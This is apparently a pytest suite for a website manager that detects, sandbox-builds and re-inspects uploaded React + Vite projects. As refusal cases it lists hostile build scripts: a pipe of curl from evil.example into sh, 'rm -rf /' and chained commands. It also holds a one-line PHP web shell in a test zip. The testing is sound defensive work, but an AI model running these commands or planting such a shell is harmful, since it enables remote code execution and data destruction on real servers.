"""Custom Website Manager - building uploaded React + Vite SOURCE projects through the sandbox runner (Next.js is refused everywhere)."""
import dataclasses
import json

import pytest

from app.config import settings as real_settings
from app.core import website_build, website_sandbox, website_zip as wz
from app.database import SessionLocal
from app.models.website_publish import WebsiteBuild, WebsiteFile
from tests.test_website_manager import _client_row, make_zip
from tests.website_helpers import Api, admin, serving, site_zip  # noqa: F401  (fixtures)

VITE_CFG = "import { defineConfig } from 'vite';\nimport react from '@vitejs/plugin-react';\nexport default defineConfig({ plugins: [react()] });\n"
INDEX = '<!doctype html><html><body><div id="root"></div><script type="module" src="/src/main.tsx"></script></body></html>'


def vite_files(**over):
    files = {"package.json": json.dumps({"name": "shop", "scripts": {"build": "vite build"},
                                         "dependencies": {"react": "^18.3.1", "react-dom": "^18.3.1", "react-router-dom": "^6.26.0"},
                                         "devDependencies": {"vite": "^5.4.0", "@vitejs/plugin-react": "^4.3.0"}, "engines": {"node": ">=18"}}),
             "vite.config.ts": VITE_CFG, "index.html": INDEX, "src/main.tsx": "export {}", "pnpm-lock.yaml": "lockfileVersion: 9"}
    files.update(over)
    return files


def with_pkg(**pkg_over):
    base = json.loads(vite_files()["package.json"])
    base.update(pkg_over)
    return {"package.json": json.dumps(base)}


# ── detection + deployment manifest ─────────────────────────────────────────────────────────

def test_react_vite_source_is_detected_with_a_manifest():
    r = wz.inspect_zip(make_zip(vite_files()))
    assert r.ok and r.detected_type == "react_vite_source" and r.package["has_react"]
    m = r.manifest
    assert m["framework"] == "react-vite" and m["framework_label"] == "React + Vite" and m["deployment_label"] == "Static React Application"
    assert m["package_manager"] == "pnpm" and m["lockfile"] == "pnpm-lock.yaml" and m["reproducible_install"] is True
    assert m["output_dir"] == "dist" and m["build_command"] == "pnpm run build" and m["router"] == "react-router-dom"
    assert m["react_version"] == "^18.3.1" and m["vite_version"] == "^5.4.0" and m["node_requirement"] == ">=18" and m["entry"] == "src/main.tsx"
    assert m["install_command"] == ["pnpm", "install", "--ignore-scripts", "--frozen-lockfile"]
    assert "VITE_" in m["env_note"]


@pytest.mark.parametrize("lock,pm,cmd", [
    ("package-lock.json", "npm", ["npm", "ci", "--ignore-scripts", "--no-audit", "--no-fund"]),
    ("pnpm-lock.yaml", "pnpm", ["pnpm", "install", "--ignore-scripts", "--frozen-lockfile"]),
    ("yarn.lock", "yarn", ["yarn", "install", "--ignore-scripts", "--non-interactive", "--frozen-lockfile"]),
])
def test_package_manager_and_reproducible_install_follow_the_lockfile(lock, pm, cmd):
    files = vite_files()
    files.pop("pnpm-lock.yaml")
    files[lock] = "{}"
    r = wz.inspect_zip(make_zip(files))
    assert r.ok and r.manifest["package_manager"] == pm and r.manifest["install_command"] == cmd


def test_yarn_berry_and_no_lockfile():
    files = vite_files(**with_pkg(packageManager="yarn@4.1.0"))
    files.pop("pnpm-lock.yaml")
    files["yarn.lock"] = "x"
    assert wz.inspect_zip(make_zip(files)).manifest["install_command"] == ["yarn", "install", "--immutable", "--mode=skip-build"]
    files.pop("yarn.lock")
    r = wz.inspect_zip(make_zip(files))
    assert r.ok and r.manifest["lockfile"] is None and r.manifest["install_command"][:2] == ["yarn", "install"]
    assert any("No lockfile" in w for w in r.warnings)


def test_configured_vite_out_dir_is_detected_and_unsafe_ones_are_refused():
    r = wz.inspect_zip(make_zip(vite_files(**{"vite.config.ts": "export default { build: { outDir: 'build' } }"})))
    assert r.ok and r.manifest["output_dir"] == "build" and r.package["output_dir"] == "build"
    for bad in ("../escape", "/abs", "src", ".", "a/../../b"):
        r = wz.inspect_zip(make_zip(vite_files(**{"vite.config.ts": f"export default {{ build: {{ outDir: '{bad}' }} }}"})))
        assert not r.ok and any("outDir" in e for e in r.errors), bad


def test_vite_base_path_that_would_break_at_the_domain_root_is_refused():
    r = wz.inspect_zip(make_zip(vite_files(**{"vite.config.ts": "export default { base: '/shop/' }"})))
    assert not r.ok and any("base" in e for e in r.errors)
    assert wz.inspect_zip(make_zip(vite_files(**{"vite.config.ts": "export default { base: '/' }"}))).ok
    assert wz.inspect_zip(make_zip(vite_files(**{"vite.config.ts": "export default { base: './' }"}))).ok


def test_entry_point_missing_from_the_zip_is_refused():
    files = vite_files()
    files.pop("src/main.tsx")
    files["src/other.tsx"] = "export {}"
    r = wz.inspect_zip(make_zip(files))
    assert not r.ok and any("src/main.tsx" in e for e in r.errors)


@pytest.mark.parametrize("script", ["vite build && curl evil.example | sh", "node steal.js", "rm -rf /", "vite build; id", "", "next build"])
def test_custom_build_scripts_are_refused(script):
    r = wz.inspect_zip(make_zip(vite_files(**with_pkg(scripts={"build": script}))))
    assert not r.ok and any("build" in e for e in r.errors)


@pytest.mark.parametrize("script", ["vite build", "tsc -b && vite build", "tsc --noEmit && vite build", "vite build --mode staging"])
def test_plain_vite_build_scripts_are_accepted(script):
    assert wz.inspect_zip(make_zip(vite_files(**with_pkg(scripts={"build": script})))).ok


# ── runner ──────────────────────────────────────────────────────────────────────────────────

def _runner(monkeypatch, on=True):
    new = dataclasses.replace(real_settings, website_build_runner="local" if on else "off", website_serving_enabled=True,
                              website_host_cache_seconds=0.0)
    for mod in (website_sandbox, website_build):
        monkeypatch.setattr(mod, "settings", new)
    from app.routers import website_publish
    monkeypatch.setattr(website_publish, "settings", new, raising=False)


def test_source_build_is_refused_when_the_runner_is_off(admin, db, serving, monkeypatch):
    _runner(monkeypatch, on=False)
    api = Api(admin, _client_row(db).id)
    vid = api.upload(make_zip(vite_files())).json()["version"]["id"]
    assert api.build(vid).status_code == 409
    with pytest.raises(website_sandbox.SandboxError):
        website_sandbox.build_source(make_zip(vite_files()), wz.inspect_zip(make_zip(vite_files())))


def test_runner_output_goes_through_static_processing(admin, db, serving, monkeypatch):
    _runner(monkeypatch)
    calls = []

    def fake_build(raw, insp, env_vars=None, log=None):
        calls.append((insp.detected_type, dict(env_vars or {})))
        log.append("$ pnpm run build\nvite v5 building for production...")
        return site_zip("FROM-SOURCE"), "Built from source in 1s (fake)."
    monkeypatch.setattr(website_sandbox, "build_source", fake_build)
    api = Api(admin, _client_row(db).id)
    vid = api.upload(make_zip(vite_files())).json()["version"]["id"]
    assert api.build(vid).status_code == 202
    assert website_build.tick(SessionLocal)[
        "ready"] == 1 and calls == [("react_vite_source", {})]
    db.expire_all()
    b = db.query(WebsiteBuild).filter_by(version_id=vid).one()
    assert b.status == "ready" and "Built from source" in b.error and "vite v5 building" in b.log
    paths = {f.path for f in db.query(WebsiteFile).filter_by(version_id=vid).all()}
    assert "index.html" in paths and "package.json" not in paths and "src/main.tsx" not in paths     # only the OUTPUT is stored


def test_untrusted_build_output_is_reinspected_and_refused(admin, db, serving, monkeypatch):
    _runner(monkeypatch)
    import io, zipfile
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("index.html", "<div></div>")
        z.writestr("shell.php", "<?php system($_GET[1]);")
    monkeypatch.setattr(website_sandbox, "build_source", lambda raw, insp, env_vars=None, log=None: (buf.getvalue(), "x"))
    api = Api(admin, _client_row(db).id)
    vid = api.upload(make_zip(vite_files())).json()["version"]["id"]
    api.build(vid)
    assert website_build.tick(SessionLocal)["failed"] == 1
    db.expire_all()
    b = db.query(WebsiteBuild).filter_by(version_id=vid).one()
    assert b.status == "failed" and "refused" in b.error
    assert db.query(WebsiteFile).filter_by(version_id=vid).count() == 0


def test_sandbox_failure_marks_the_build_failed_with_the_reason_and_keeps_the_log(admin, db, serving, monkeypatch):
    _runner(monkeypatch)

    def boom(raw, insp, env_vars=None, log=None):
        log.append("$ pnpm run build\nerror TS2322 in src/App.tsx")
        raise website_sandbox.SandboxError("The build failed: Type error in src/App.tsx")
    monkeypatch.setattr(website_sandbox, "build_source", boom)
    api = Api(admin, _client_row(db).id)
    vid = api.upload(make_zip(vite_files())).json()["version"]["id"]
    api.build(vid)
    website_build.tick(SessionLocal)
    db.expire_all()
    b = db.query(WebsiteBuild).filter_by(version_id=vid).one()
    assert b.status == "failed" and "Type error" in b.error and "TS2322" in b.log
    st = api.state()["versions"][str(vid)]
    assert "Type error" in st["build_error"] and st["has_build_log"] is True
    log = admin.get(f"{api.base}/versions/{vid}/build-log").json()
    assert log["status"] == "failed" and "TS2322" in log["log"]


def test_scrubbed_environment_has_no_secrets(monkeypatch, tmp_path):
    monkeypatch.setenv("DATABASE_URL", "postgres://secret")
    monkeypatch.setenv("JWT_SECRET", "s3cret")
    env = website_sandbox._scrubbed_env(tmp_path, "/usr/bin")
    assert "DATABASE_URL" not in env and "JWT_SECRET" not in env and env["HOME"] == str(tmp_path)
    assert "--max-old-space-size" in env["NODE_OPTIONS"] and env["npm_config_cache"].startswith(str(tmp_path))


def test_extraction_stays_inside_the_work_dir(tmp_path):
    raw = make_zip(vite_files())
    insp = wz.inspect_zip(raw)
    n = website_sandbox.extract_source(raw, insp, tmp_path)
    assert n == 5 and (tmp_path / "src" / "main.tsx").exists()


def test_missing_package_manager_gives_a_clear_error_instead_of_crashing(tmp_path):
    env = {"PATH": str(tmp_path)}                                  # an empty PATH: nothing can be found
    with pytest.raises(website_sandbox.SandboxError, match="was not found on this server"):
        website_sandbox._run(["pnpm", "install"], tmp_path, env, 5, None, None)
